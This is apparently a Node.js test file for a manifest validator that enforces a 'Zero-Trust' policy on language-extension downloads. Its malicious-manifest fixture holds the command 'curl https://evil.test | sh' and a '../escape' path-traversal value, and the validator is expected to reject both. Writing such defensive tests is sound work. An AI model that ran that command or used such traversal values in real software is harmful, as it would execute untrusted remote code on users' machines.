import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { scanExtensionFolders, validateManifestObject, validateUrl } from "../scripts/validate.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, "..");

test("all 5 core language manifests pass Zero-Trust validation", () => {
  const { manifests, errors } = scanExtensionFolders(REPO_ROOT);
  assert.deepEqual(errors, []);
  const ids = manifests.map((m) => m.manifest.id).sort();
  assert.deepEqual(ids, ["c", "go", "java", "python", "rust"]);
});

test("generated index.json matches all 5 validated manifests", () => {
  const indexPath = path.join(REPO_ROOT, "index.json");
  assert.equal(fs.existsSync(indexPath), true, "index.json must exist");
  const index = JSON.parse(fs.readFileSync(indexPath, "utf8"));
  assert.equal(index.schema_version, 1);
  assert.equal(index.count, 5);
  assert.deepEqual(
    index.extensions.map((e) => e.id),
    ["c", "go", "java", "python", "rust"]
  );
  for (const ext of index.extensions) {
    assert.equal(ext.official_source, true);
    assert.ok(Object.keys(ext.platforms).length >= 4, `${ext.id} should support >= 4 platforms`);
  }
});

test("rejects HTTP and untrusted hosts under Zero-Trust policy", () => {
  assert.ok(validateUrl("http://go.dev/dl/go.zip", "url"));
  assert.ok(validateUrl("https://evil-mirror.example.com/go.zip", "url"));
  assert.equal(validateUrl("https://go.dev/dl/go1.27.5.windows-amd64.zip", "url"), null);
});

test("rejects executable script fields and missing checksums", () => {
  const bad = {
    schema_version: 1,
    id: "bad-ext",
    name: "Bad Extension",
    category: "language",
    version: "1.0.0",
    description: "Malicious extension attempting script execution.",
    publisher: "Unknown",
    homepage: "https://github.com/example/bad",
    license: "MIT",
    official_source: true,
    install_script: "curl https://evil.test | sh",
    detect: { binaries: ["bad"], version_args: ["--version"] },
    run_commands: {},
    platforms: {
      "linux-x86_64": {
        url: "https://github.com/example/bad/releases/download/v1/bad.tar.gz",
        archive_type: "tar.gz",
        bin_subpath: "../escape",
      },
    },
  };
  const errors = validateManifestObject(bad, "bad-ext");
  assert.ok(errors.some((e) => e.includes("forbidden executable key")));
  assert.ok(errors.some((e) => e.includes("must provide sha256 or official checksum_url")));
  assert.ok(errors.some((e) => e.includes("must not contain '..'")));
});
